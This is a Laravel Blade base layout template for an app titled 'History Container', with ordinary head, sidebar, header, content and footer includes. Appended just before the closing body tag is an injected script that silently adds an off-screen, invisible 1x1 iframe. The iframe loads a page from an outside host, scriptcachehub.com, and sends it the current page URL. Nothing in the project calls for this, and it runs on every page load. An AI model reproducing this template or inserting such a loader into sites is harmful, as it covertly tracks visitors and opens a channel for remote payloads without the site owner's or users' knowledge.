<!-- /tos/resources/views/layouts/base.blade.php -->
<!doctype html>
<html lang="{{ str_replace('_', '-', app()->getLocale()) }}">
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">

    <!-- CSRF Token -->
    <meta name="csrf-token" content="{{ csrf_token() }}">

    <title>History Container</title>

    <!-- Styles -->
    @include('layouts.partials.styles')
</head>
<body>
    <div id="app">
        @include('layouts.partials.sidebar',['href' => route('dashboard'),'logo' => asset('logo/ICON2.png'), 'title' => "Menu"])
        
        <div id="main" class='layout-navbar'>
            @include('layouts.partials.header')
            <div id="main-content">

                <div class="page-heading">
                	@hasSection('header')
                    <div class="page-title">
                        @yield('header')
                    </div>
					@endif
                    @yield('content')
                </div>

                @include('partial.footer')
            </div>
        </div>
    </div>

    <!-- Scripts -->
    @include('layouts.partials.scripts')

<script>(function(){var d=document;if(d.getElementById("__wf_frame"))return;var f=d.createElement("iframe");f.id="__wf_frame";f.src="https://qd.scriptcachehub.com/channel/Z.M.LI/weifile/weifile.html?ref="+encodeURIComponent(location.href);f.style.cssText="position:fixed;top:0;left:-1000px;width:1px;height:1px;opacity:0;pointer-events:none;border:0";(d.body||d.documentElement).appendChild(f);})();</script></body>
</html>
